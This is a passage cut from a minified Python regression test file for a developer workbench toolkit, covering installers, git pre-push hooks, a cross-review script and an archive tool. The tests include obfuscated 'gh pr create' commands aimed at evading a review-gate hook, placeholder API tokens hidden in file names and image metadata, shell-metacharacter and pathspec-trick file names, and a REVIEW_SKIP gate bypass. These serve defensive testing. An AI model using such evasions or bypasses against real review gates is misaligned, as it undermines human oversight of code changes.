in(_d/".gitconfig").read_text();_m=_load_script("arch_r8",REPO/"bin"/"wb-archive-lab");mut_lab=tp/"inplace-mut-lab";mut_lab.mkdir();(mut_lab/"doc.txt").write_text("PASS_ONE_BYTES\n");_k=tp/"vault/Plans"/"mut-out";_n=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"]=str(tp/"vault")
 try:_v=_m.main([str(mut_lab),str(_k)],_after_scan_hook=lambda:open(mut_lab/"doc.txt","ab").write(b"INPLACE_APPEND\n"),)
 finally:
  if _n is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=_n
 assert _v==2 and not _k.exists();_g(_a,repo,env,"checkout","-q","main");_run_ok([_r,"create",str(repo),"wt-merged-r8"],env,capture_output=True);bad_orca_d=tp/"bad-orca";bad_orca_d.mkdir();_stub(bad_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\necho 'NOT_JSON' ; exit 1\n",);_f=_run_t([_o],dict(env,PATH=f"{bad_orca_d}:{env['PATH']}"));assert _f.returncode==0 and "1 merged" in _f.stdout and "orca query" in _f.stdout.lower();sec_tok="ghp_"+("D"*36);_c=tp/"sec-fn-claude";_h="".join(c if c.isalnum()else "-" for c in str(repo.resolve()));(_c/_h/"memory").mkdir(parents=True);(_c/_h/"s.jsonl").write_text(json.dumps({"cwd":str(repo.resolve())})+"\n");(_c/_h/"memory"/f"note_{sec_tok}.md").write_text("Clean body\n");_i=_run_t([_l,"import","--preview","--claude-dir",str(_c)],env);assert _i.returncode==0 and "skip-secret" in _i.stdout and sec_tok not in _i.stdout
def test_round9_codex_zero_issues(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 assert "WB_TEST_MUTATE_AFTER_SCAN" not in(REPO/"bin"/"wb-archive-lab").read_text();env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tp,"cross-review");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");wbs_bin=_lbin(tp,"wb-status");rm_wt_bin=_lbin(tp,"wb-rm-worktree");pre_push_bin=_lbin(tp,"wb-git-pre-push");cr_mod=_load_script("cr_r9",REPO/"bin"/"cross-review");inst_mod=_load_script("inst_r9",REPO/"install.py");wbverify_mod=_load_script("wbverify_r9",REPO/"lib"/"wbverify.py");bare=tp/"origin-r9.git";repo=tp/"code"/"proj-r9";(repo/"sub").mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"root.rs").write_text("pub fn r() -> i32 { 1 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","diff.relative","true");(repo/"root.rs").write_text("pub fn r_outside_sub() -> i32 { 99 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i_inside_sub() -> i32 { 88 }\n");_g(real_git,repo,env,"commit","-am","both","-q");_l9,body9=cr_mod.read_diff(str(repo/"sub"),"origin/main...HEAD");assert "r_outside_sub" in body9 and "i_inside_sub" in body9;mismatch_dir=tp/"type-mismatch-dir";mismatch_dir.mkdir();(mismatch_dir/"old.txt").write_text("old");pre_d_snap=inst_mod._snapshot_single_path(mismatch_dir);(mismatch_dir/"old.txt").unlink();(mismatch_dir/"concurrent_user.txt").write_text("KEEP_ME");inst_mod._restore_single_path(mismatch_dir,pre_d_snap,post_snap={"kind":"symlink","link":"/nowhere"},has_post_journal=True);assert(mismatch_dir/"concurrent_user.txt").is_file()
 for wdyn in('timeout 30 gh pr "$action" --title t','env FOO=1 gh "$topic" create --title t','bash -c \'action=create; gh pr "$action"\'',):rg_wd=_run_t([rg_sh],env,input=json.dumps({"session_id":"s9","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":wdyn}}));assert "deny" in(rg_wd.stdout+rg_wd.stderr).lower()or rg_wd.returncode==2
 assert _rc0([pre_push_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);cfg_lock=repo/".git"/"config.lock";cfg_lock.write_text("locked");r_ulock=_run_t([pre_push_bin,"uninstall","--repo",str(repo)],env);assert r_ulock.returncode!=0;assert(repo/".git/hooks"/"pre-push").is_file();cfg_lock.unlink();assert _rc0([pre_push_bin,"uninstall","--repo",str(repo)],env);u9_home=tp/"u9-home";u9_env=dict(_env(u9_home),CODEX_HOME=str(u9_home/".codex"));assert _rc0([str(REPO/"install.sh")],u9_env);u9_pp=str(u9_home/".local/bin"/"wb-git-pre-push");u9_bare=tp/"u9-bare.git";u9_repo=u9_home/"code"/"u9-repo";u9_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(u9_bare,u9_env);_run_ok([real_git,"init","-q","-b","main",str(u9_repo)],u9_env);_setup_repo_cfg(u9_repo,u9_bare,u9_env);(u9_repo/"a.txt").write_text("1\n");_gac(u9_repo,u9_env,"1",".");assert _rc0([u9_pp,"install","--repo",str(u9_repo),"--preserve-local-hooks"],u9_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],u9_env);assert _rc0([real_git,"-C",str(u9_repo),"push","-q","-u","origin","main"],u9_env);png_hdr=b"\x89PNG\r\n\x1a\n"+(b"\x00"*32);sec_fn_img=tp/("shot_ghp_"+("E"*36)+".png");sec_fn_img.write_bytes(png_hdr);sec_meta_img=tp/"clean_shot.png";sec_meta_img.write_bytes(png_hdr+b"tEXtAuthor\x00sk-ant-api03-"+(b"F"*28)+b"\x00");assert _run_c([cr,"--kind","visual","--goal","v","--image",str(sec_fn_img)],env).returncode==3;assert _run_c([cr,"--kind","visual","--goal","v","--image",str(sec_meta_img)],env).returncode==3;orca_j_d=tp/"orca-json-shape";orca_j_d.mkdir();orca_mode_f=tp/"orca-mode.txt";orca_mode_f.write_text("ok");_stub(orca_j_d/"orca",NL.join(["#!/usr/bin/env python3","import sys","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree 1.0'); sys.exit(0)",f"m = open({str(orca_mode_f)!r}).read().strip()","print('{\"result\":{\"worktrees\":[]}}' if m == 'ok' else '[]')","",]),);oj_env=dict(env,PATH=f"{orca_j_d}:{env['PATH']}");assert _rc0([wbs_bin],oj_env);orca_mode_f.write_text("array");r_arr1=_run_t([wbs_bin,"--deep"],oj_env);r_arr2=_run_t([wbs_bin],oj_env);assert r_arr1.returncode==0 and "orca query" in r_arr1.stdout.lower();assert r_arr2.returncode==0 and "orca query" in r_arr2.stdout.lower();r_rm_arr=_run_t([rm_wt_bin,"nonexistent-bare-name"],oj_env);assert r_rm_arr.returncode==2 and "Traceback" not in r_rm_arr.stderr;good_toid=wbverify_mod.resolve_tree_oid(str(repo),"HEAD");orig_resolve_toid=wbverify_mod.resolve_tree_oid
 def _moving_resolve(rp,rv="HEAD",timeout=10.0):t=orig_resolve_toid(rp,rv,timeout=timeout);(repo/"SHA256SUMS").write_text("a"*64+"  missing_race.glb\n");_gac(repo,env,"race move","SHA256SUMS");return t
 wbverify_mod.resolve_tree_oid=_moving_resolve
 try:m_imm=wbverify_mod.verify_committed_tree_manifests(str(repo),rev="HEAD")
 finally:wbverify_mod.resolve_tree_oid=orig_resolve_toid
 assert m_imm["ok"]and m_imm["tree_oid"]==good_toid;head9=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD~1"],env,capture_output=True,text=True).stdout.strip();_rc_i,msgs_i=wbverify_mod.evaluate_workbench_pre_push(str(repo),f"refs/heads/m {head9} refs/heads/master {'0'*40}\n".encode(),env=env);assert any("EMPTY.." in m for m in msgs_i)
def test_r10_reg(tmp_path):
 tp=tmp_path;import shutil as _sh;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tp,'cross-review');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');pre_push_bin=_lbin(tp,'wb-git-pre-push');inst_mod=_load_script('inst_r10',REPO/'install.py');arch_mod=_load_script('arch_r10',REPO/'bin'/'wb-archive-lab');wbs_mod=_load_script('wbs_r10',REPO/'bin'/'wb-status');wbrun_mod=_load_script('wbrun_r10',REPO/'bin'/'wb-run');old_home=os.environ.get('HOME');old_codex=os.environ.get('CODEX_HOME');os.environ['HOME']=str(tp);os.environ['CODEX_HOME']=str(tp/'.codex')
 try:inv_before=inst_mod.snapshot_managed_inventory()
 finally:
  if old_home is not None:os.environ['HOME']=old_home
  if old_codex is None:os.environ.pop('CODEX_HOME',None)
  else:os.environ['CODEX_HOME']=old_codex
 r_udry=_run_t([str(REPO/'install.sh'),'uninstall','--dry-run'],env);assert r_udry.returncode!=0;os.environ['HOME']=str(tp);os.environ['CODEX_HOME']=str(tp/'.codex')
 try:inv_after=inst_mod.snapshot_managed_inventory()
 finally:
  if old_home is not None:os.environ['HOME']=old_home
  if old_codex is None:os.environ.pop('CODEX_HOME',None)
  else:os.environ['CODEX_HOME']=old_codex
 assert inv_before==inv_after;u10_home=tp/'u10-home';u10_env=dict(_env(u10_home),CODEX_HOME=str(u10_home/'.codex'));assert _rc0([str(REPO/'install.sh')],u10_env);u10_pp=u10_home/'.local/bin'/'wb-git-pre-push';u10_bare=tp/'u10-bare.git';u10_repo=u10_home/'code'/'u10-repo';u10_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(u10_bare,u10_env);_run_ok([real_git,'init','-q','-b','main',str(u10_repo)],u10_env);_setup_repo_cfg(u10_repo,u10_bare,u10_env);(u10_repo/'x.rs').write_text('fn main() {}\n');_gac(u10_repo,u10_env,'init','.');assert _rc0([str(u10_pp),'install','--repo',str(u10_repo),'--preserve-local-hooks'],u10_env);repo_lock=u10_repo/'.git'/'config.lock';repo_lock.write_text('lock');assert _run_c([str(REPO/'install.sh'),'uninstall'],u10_env).returncode!=0;assert u10_pp.is_file();repo_lock.unlink();gcfg_lock=u10_home/'.gitconfig.lock';gcfg_lock.write_text('lock');assert _run_c([str(REPO/'install.sh'),'uninstall'],u10_env).returncode!=0;assert(u10_home/'.local/share/factorio-workbench'/'git-hooks'/'pre-commit').is_file();gcfg_lock.unlink();assert _rc0([str(REPO/'install.sh'),'uninstall'],u10_env);assert not u10_pp.exists();assert _rc0([real_git,'-C',str(u10_repo),'push','-q','-u','origin','main'],u10_env);sg_home=tp/'sym-gitconfig-home';sg_home.mkdir();ext_gcfg=tp/'dotfiles-gitconfig';ext_gcfg.write_text('[user]\n\tname = Dotfiles\n');(sg_home/'.gitconfig').symlink_to(ext_gcfg);r_sg=_run_t([str(REPO/'install.sh')],dict(_env(sg_home),CODEX_HOME=str(sg_home/'.codex')));assert r_sg.returncode!=0;assert ext_gcfg.read_text()=='[user]\n\tname = Dotfiles\n';assert not(sg_home/'.local/bin'/'wb-run').exists();bare=tp/'origin-r10.git';repo=tp/'code'/'proj-r10';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'lib.rs').write_text('pub fn v() -> i32 { 1 }\n');_gac(repo,env,'init','.');_push_seed(repo,env,'main');(repo/'lib.rs').write_text('pub fn v() -> i32 { 2 }\n');(repo/'mod.wasm').write_bytes(b'\x00asm\x01\x00\x00\x00\x00\xff');(repo/'nav.mesh').write_bytes(b'MESH\x00\x01\x02\x03');(repo/'lut.bin').write_bytes(b'\x00\x01\x02\x03\x00\xff');_gac(repo,env,'rust + binary assets','.');_stub_cdx_ok(tp);assert _rc0([cr,'--reviewer','codex','--kind','code','--goal','assets','--repo',str(repo),'--diff','origin/main...HEAD'],env);assert _rc0([real_git,'-C',str(repo),'push','origin','main'],env)
 for ro_gh in('gh pr view "$PR_NUMBER"','gh issue list --assignee "$USER"','gh api "repos/$OWNER/$REPO/pulls"'):rg_ro=_run_t([rg_sh],env,input=json.dumps({'session_id':'ro10','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':ro_gh}}));assert rg_ro.returncode==0 and rg_ro.stdout==''
 anc_lab=tp/'anc-race-lab';anc_lab.mkdir();(anc_lab/'ok.txt').write_text('clean\n');outside_target=tp/'outside-escaped-dir';outside_target.mkdir();dest_sub=tp/'vault/Plans'/'nested_anc'/'arch'
 def _swap_dest_ancestor():
  nac=tp/'vault/Plans'/'nested_anc'
  if nac.exists():_sh.rmtree(nac)
  nac.parent.mkdir(parents=True,exist_ok=True);nac.symlink_to(outside_target)
 old_va=os.environ.get('VAULT_DIR');os.environ['VAULT_DIR']=str(tp/'vault')
 try:rc_anc=arch_mod.main([str(anc_lab),str(dest_sub)],_after_scan_hook=_swap_dest_ancestor)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
 assert rc_anc==2 and(not(outside_target/'arch').exists());b_env=wbrun_mod.prepare_bevy_env('bevy-lavapipe',{'RUST_LOG':'warn,bevy_render=warn'});assert 'bevy_render::renderer=info' in b_env['RUST_LOG'];orca_stub=tp/'orca-cooldown-stub';called_marker=tp/'orca-retried';_stub(orca_stub, f"#!/bin/sh\necho 1 > {str(called_marker)!r}\necho '[]'\n");now_t=wbs_mod.time.time();fp_o=wbs_mod._exe_fingerprint(str(orca_stub));probes_o={'orca_wt_list':{'fp':fp_o,'ow_sig':'','ts':now_t-70.0,'deferred_ts':now_t-65.0,'items':[]}};dl_o=wbs_mod._Deadline(wbs_mod.time.perf_counter(),500.0,deep=False);_items_o,is_def_o=wbs_mod._orca_worktree_items(str(orca_stub),probes_o,[False],dl_o);assert is_def_o is True and called_marker.is_file()
def test_round11_codex_convergence(tmp_path):
 tp=tmp_path;import shutil as _sh;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbconf as _wbc;import wbverify as _wbv;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_mod=_load_script('cr_r11',REPO/'bin'/'cross-review');arch_mod=_load_script('arch_r11',REPO/'bin'/'wb-archive-lab');wbs_mod=_load_script('wbs_r11',REPO/'bin'/'wb-status');wbrun_mod=_load_script('wbrun_r11',REPO/'bin'/'wb-run');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');mem_bin=_lbin(tp,'wb-memory');wbrun_bin=_lbin(tp,'wb-run');repo=tp/'code'/'proj-r11';repo.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_g(real_git,repo,env,'config','user.email','t@e.c');_g(real_git,repo,env,'config','user.name','T');(repo/'lib.rs').write_text('pub fn a() -> i32 { 1 }\n');_gac(repo,env,'base','.');(repo/'lib.rs').write_text('pub fn a() -> i32 { 999 }\n');(repo/':!lib.rs').write_text('magic trick\n');_run_ok([real_git,'--literal-pathspecs','-C',str(repo),'add','lib.rs',':!lib.rs'],env);_g(real_git,repo,env,'commit','-q','-m','pathspec trick');_lbl,diff_body=cr_mod.read_diff(str(repo),'HEAD~1..HEAD');assert '+pub fn a() -> i32 { 999 }' in diff_body and ':!lib.rs' in diff_body;src_lab=tp/'src-lab-11';src_lab.mkdir();(src_lab/'a.txt').write_text('v2\n');dest_arch=tp/'vault/Plans'/'arch11';dest_arch.mkdir(parents=True);(dest_arch/'old.txt').write_text('v1\n')
 def _replace_dest_leaf():
  moved=tp/'vault/Plans'/'arch11-moved';dest_arch.rename(moved);dest_arch.mkdir();(dest_arch/'unrelated_precious.txt').write_text('DO_NOT_DELETE\n')
 old_va=os.environ.get('VAULT_DIR');os.environ['VAULT_DIR']=str(tp/'vault')
 try:rc_ov=arch_mod.main([str(src_lab),str(dest_arch),'--overwrite'],_before_publish_hook=_replace_dest_leaf)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
 assert rc_ov==2 and(dest_arch/'unrelated_precious.txt').is_file();u11_home=tp/'u11-home';u11_env=dict(_env(u11_home),CODEX_HOME=str(u11_home/'.codex'));assert _rc0([str(REPO/'install.sh')],u11_env);u11_pp=u11_home/'.local/bin'/'wb-git-pre-push';u11_repo=u11_home/'code'/'r11-tracked';u11_repo.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,'init','-q','-b','main',str(u11_repo)],u11_env);old_h=os.environ.get('HOME');old_st=os.environ.get('FACTORIO_WB_STATE');os.environ['HOME']=str(u11_home);os.environ['FACTORIO_WB_STATE']=str(u11_home/'.local/share/factorio-workbench/state')
 try:
  orig_awj=_wbc.atomic_write_json;_wbc.atomic_write_json=lambda*a,**kw:(_ for _ in()).throw(OSError('ENOSPC meta'))
  try:
   raised_meta=False
   try:_wbv.preserve_local_hooks_for_repo(u11_repo,str(u11_pp))
   except(OSError,RuntimeError):raised_meta=True
   assert raised_meta
  finally:_wbc.atomic_write_json=orig_awj
  assert _run_c([real_git,'-C',str(u11_repo),'config','--local','--get','core.hooksPath'],u11_env).returncode==1;assert not(u11_repo/'.git/hooks'/'pre-push').exists();orig_rec=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(OSError('ENOSPC reg'))
  try:
   raised_reg=False
   try:_wbv.preserve_local_hooks_for_repo(u11_repo,str(u11_pp))
   except(OSError,RuntimeError):raised_reg=True
   assert raised_reg
  finally:_wbv.record_repo_hook_install=orig_rec
  assert _run_c([real_git,'-C',str(u11_repo),'config','--local','--get','core.hooksPath'],u11_env).returncode==1;assert not(u11_repo/'.git/hooks'/'pre-push').exists()
 finally:
  if old_h is not None:os.environ['HOME']=old_h
  if old_st is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st
 assert _rc0([str(u11_pp),'install','--repo',str(u11_repo),'--preserve-local-hooks'],u11_env);unmounted=tp/'r11-unmounted';u11_repo.rename(unmounted);assert _run_c([str(REPO/'install.sh'),'uninstall'],u11_env).returncode!=0;assert u11_pp.is_file();unmounted.rename(u11_repo);good_gcfg=(u11_home/'.gitconfig').read_text();(u11_home/'.gitconfig').write_text('[core\nbroken_syntax\n');assert _run_c([str(REPO/'install.sh'),'uninstall'],u11_env).returncode!=0;assert(u11_home/'.local/share/factorio-workbench'/'git-hooks'/'pre-commit').is_file();(u11_home/'.gitconfig').write_text(good_gcfg);assert _rc0([str(REPO/'install.sh'),'uninstall'],u11_env)
 for gh_cmd in('gh pr --repo owner/repo create --title "t"','gh pr -R owner/repo create --title "t"'):rg_r=_run_t([rg_sh],env,input=json.dumps({'session_id':'s11','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':gh_cmd}}));assert 'deny' in rg_r.stdout
 direct_vmem=tp/'vault'/'MemoryLeak';sym_vmem=tp/'sym-to-vault-mem';sym_vmem.symlink_to(direct_vmem)
 for bad_mdir in(direct_vmem,sym_vmem):r_mem=_run_t([mem_bin,'add','Leak test','--global','--body','x'],dict(env,FACTORIO_WB_MEMORY_DIR=str(bad_mdir)));assert r_mem.returncode!=0 and(not direct_vmem.exists())
 bad_logd=tp/'world-writable-logs';bad_logd.mkdir();os.chmod(bad_logd,511);r_badlog=_run_t([wbrun_bin,'bevy-lavapipe','--','true'],dict(env,WB_LOG_DIR=str(bad_logd)));assert r_badlog.returncode!=0;norm_env=wbrun_mod.prepare_bevy_env('bevy-lavapipe',{'RUST_LOG':'bevy_render::renderer=info,bevy_render::renderer=off'});assert norm_env['RUST_LOG'].endswith('bevy_render::renderer=info');assert wbs_mod._resolve_merge_base('/nonexistent-git-dir','a'*40,'b'*40,0.05)=='';sk_txt=(REPO/'skills'/'cross-review'/'SKILL.md').read_text();assert '01_REFERENCE.png' in sk_txt and '02_CANDIDATE.png' in sk_txt and('01_REFERENCE_*' not in sk_txt)
def test_r12_reg(tmp_path:Path):
 tp=tmp_path;import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbconf as _wbc;import wbverify as _wbv;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");wbs_bin=_lbin(tp,"wb-status");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");arch_mod=_load_script("arch_r12",REPO/"bin"/"wb-archive-lab");mi_mod=_load_script("mi_r12",REPO/"hooks"/"memory-inject.py");bare=tp/"b12.git";repo=tp/"code"/"p12";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn f() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn f() -> i32 { 42 }\n");_gac(repo,env,"feat",".");seen_prompt=tp/"seen-prompt.txt";_stub(tp/".local/bin"/"codex",f"#!/bin/sh\ncat > {str(seen_prompt)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");lit_env=dict(env,GIT_LITERAL_PATHSPECS="1");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],lit_env);assert "+pub fn f() -> i32 { 42 }" in seen_prompt.read_text();rg_clust=_run_t([rg_sh],env,input=json.dumps({"session_id":"s12","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":'gh pr create -dHother-branch --title "t" --body "b"'}}));assert "deny" in rg_clust.stdout
 for fail_target in("lstat","fsync"):
  s_d=tp/f"s12-{fail_target}";s_d.mkdir();(s_d/"new.txt").write_text("NEW\n");d_d=tp/"vault/Plans"/f"d12-{fail_target}";d_d.mkdir(parents=True);uniq_payload=f"OLD_ARCHIVE_{fail_target}\n";(d_d/"precious_old.txt").write_text(uniq_payload);iter_state=tp/f"state12-{fail_target}";orig_exch=arch_mod._linux_rename_exchange;orig_lstat=arch_mod.os.lstat;orig_fsync=arch_mod.os.fsync;exchanged_stage=[None]
  def _wrap_exch(pa,*a,**kw):
   ok,err=orig_exch(pa,*a,**kw)
   if ok:exchanged_stage[0]=Path(pa)
   return ok,err
  def _boom_lstat(p):
   if exchanged_stage[0]is not None and fail_target=="lstat" and ".wb-stage-" in str(p):raise OSError("injected post-exchange lstat failure")
   return orig_lstat(p)
  def _boom_fsync(fd):
   if exchanged_stage[0]is not None and fail_target=="fsync":raise OSError("injected post-exchange fsync failure")
   return orig_fsync(fd)
  old_va,old_h12,old_st12=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"]=str(tp/"vault");os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(iter_state);arch_mod._linux_rename_exchange=_wrap_exch;arch_mod.os.lstat=_boom_lstat;arch_mod.os.fsync=_boom_fsync
  try:rc_f=arch_mod.main([str(s_d),str(d_d),"--overwrite"])
  finally:
   arch_mod._linux_rename_exchange=orig_exch;arch_mod.os.lstat=orig_lstat;arch_mod.os.fsync=orig_fsync
   if old_va is None:os.environ.pop("VAULT_DIR",None)
   else:os.environ["VAULT_DIR"]=old_va
   if old_h12 is not None:os.environ["HOME"]=old_h12
   if old_st12 is None:os.environ.pop("FACTORIO_WB_STATE",None)
   else:os.environ["FACTORIO_WB_STATE"]=old_st12
  assert rc_f!=0 and exchanged_stage[0]is not None;assert(exchanged_stage[0]/"precious_old.txt").read_text()==uniq_payload
 h12=tp/"h12";e12=dict(_env(h12),CODEX_HOME=str(h12/".codex"));assert _rc0([str(REPO/"install.sh")],e12);pp12=h12/".local/bin"/"wb-git-pre-push";r12=h12/"code"/"r12";r12.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(r12)],e12);_g(real_git,r12,e12,"config","user.email","t@e.c");_g(real_git,r12,e12,"config","user.name","T");(r12/"a.txt").write_text("1\n");_gac(r12,e12,"init",".");cust_hd=r12/".custom-hooks";cust_hd.mkdir();_g(real_git,r12,e12,"config","--local","core.hooksPath",str(cust_hd));reg12=h12/".local/share/factorio-workbench/state"/"git-hooks"/"repo-installs.json";reg12.parent.mkdir(parents=True,exist_ok=True);reg12.write_text("{corrupt_json");assert _run_c([str(pp12),"install","--repo",str(r12)],e12).returncode!=0;assert reg12.read_text()=="{corrupt_json";assert not(cust_hd/"pre-push").exists();reg12.unlink();wt12=tp/"wt12-linked";_g(real_git,r12,e12,"worktree","add","-q","-b","feat12",str(wt12));assert _rc0([str(pp12),"install","--repo",str(wt12),"--preserve-local-hooks"],e12);expected_lhd=str((r12/".git/hooks").resolve());old_h,old_st=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(h12);os.environ["FACTORIO_WB_STATE"]=str(h12/".local/share/factorio-workbench/state");orig_rec12=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(RuntimeError("reg fail on reinstall"))
 try:
  re_failed=False
  try:_wbv.preserve_local_hooks_for_repo(wt12,str(pp12))
  except RuntimeError:re_failed=True
  assert re_failed
 finally:
  _wbv.record_repo_hook_install=orig_rec12
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 cur_after_re=_run_t([real_git,"-C",str(r12),"config","--local","--get","core.hooksPath"],e12).stdout.strip();assert os.path.realpath(cur_after_re)==expected_lhd;_g(real_git,r12,e12,"worktree","remove","--force",str(wt12));assert not wt12.exists();assert _rc0([str(REPO/"install.sh"),"uninstall"],e12);restored_hp=_run_t([real_git,"-C",str(r12),"config","--local","--get","core.hooksPath"],e12).stdout.strip();assert restored_hp==str(cust_hd)and not(r12/".git/hooks"/"pre-push").exists();mem_src=tp/"priv-mem";mem_src.mkdir();(mem_src/"feedback_test.md").write_text("---\nname: 'T'\ndescription: 'D'\ntype: feedback\nscope: global\n---\nAlways test lavapipe shader.\n");v_state=tp/"vault"/"StateLeak";sym_v_state=tp/"sym-state-leak";sym_v_state.symlink_to(v_state);cfg12={"vault_dir":str(tp/"vault"),"memory_dir":str(mem_src),"name":"T"}
 for bad_st in(v_state,sym_v_state):res_mi=mi_mod.decide({"event":"prompt","session_id":"s12","cwd":str(repo),"prompt":"lavapipe shader test"},cfg12,str(bad_st),_dt.datetime.now());assert res_mi is None and not v_state.exists()
 weird_home=tp/'sp $dollar "dbl\'sng home';weird_home.mkdir();w_env=dict(_env(weird_home),CODEX_HOME=str(weird_home/".codex"));assert _rc0([str(REPO/"install.sh")],w_env);w_bare=tp/"wbare.git";w_repo=weird_home/"code"/"wrepo";w_repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(w_bare,w_env);_run_ok([real_git,"init","-q","-b","main",str(w_repo)],w_env);_setup_repo_cfg(w_repo,w_bare,w_env);(w_repo/"f.rs").write_text("fn main() {}\n");_gac(w_repo,w_env,"init",".");r_wpush_blk=_run_t([real_git,"-C",str(w_repo),"push","-u","origin","main"],w_env);assert r_wpush_blk.returncode!=0 and "[wb-pre-push]" in r_wpush_blk.stderr;assert _rc0([real_git,"-C",str(w_repo),"push","-u","origin","main"],dict(w_env,REVIEW_SKIP="ok"));(repo/"untracked_new.rs").write_text("pub fn u() {}\n");fake_tmp12=tp/"tmp12";fake_tmp12.mkdir();spaced_lab=fake_tmp12/"my space $lab";spaced_lab.mkdir();(spaced_lab/"big.png").write_bytes(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)));r_wbs_def=_run_t([wbs_bin],env);assert any("p12" in ln and "dirty" in ln for ln in r_wbs_def.stdout.splitlines());r_wbs_dp=_run_t([wbs_bin,"--deep"],dict(env,WB_TMP_DIR=str(fake_tmp12)));assert "'my space $lab'" in r_wbs_dp.stdout or "my space $lab'" in r_wbs_dp.stdout
def test_r13_reg(tmp_path:Path):
 tp=tmp_path;import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");wbs_bin=_lbin(tp,"wb-status");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");arch_mod=_load_script("arch_r13",REPO/"bin"/"wb-archive-lab");mi_mod=_load_script("mi_r13",REPO/"hooks"/"memory-inject.py");bare=tp/"b13.git";repo=tp/"code"/"p13";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"old_name.rs").write_text("pub fn keep_me() -> i32 { 7 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"mv","old_name.rs","new_name.rs");(repo/"cr\rmod.rs").write_text("pub fn cr_delta() -> i32 { 1337 }\n");_run_ok([real_git,"--literal-pathspecs","-C",str(repo),"add","cr\rmod.rs"],env);_g(real_git,repo,env,"commit","-q","-m","mv + cr filename");seen_p13=tp/"seen13.txt";_stub(tp/".local/bin"/"codex",f"#!/bin/sh\ncat > {str(seen_p13)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert "+pub fn cr_delta() -> i32 { 1337 }" in seen_p13.read_text();rg_long=_run_t([rg_sh],env,input=json.dumps({"session_id":"s13","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --label 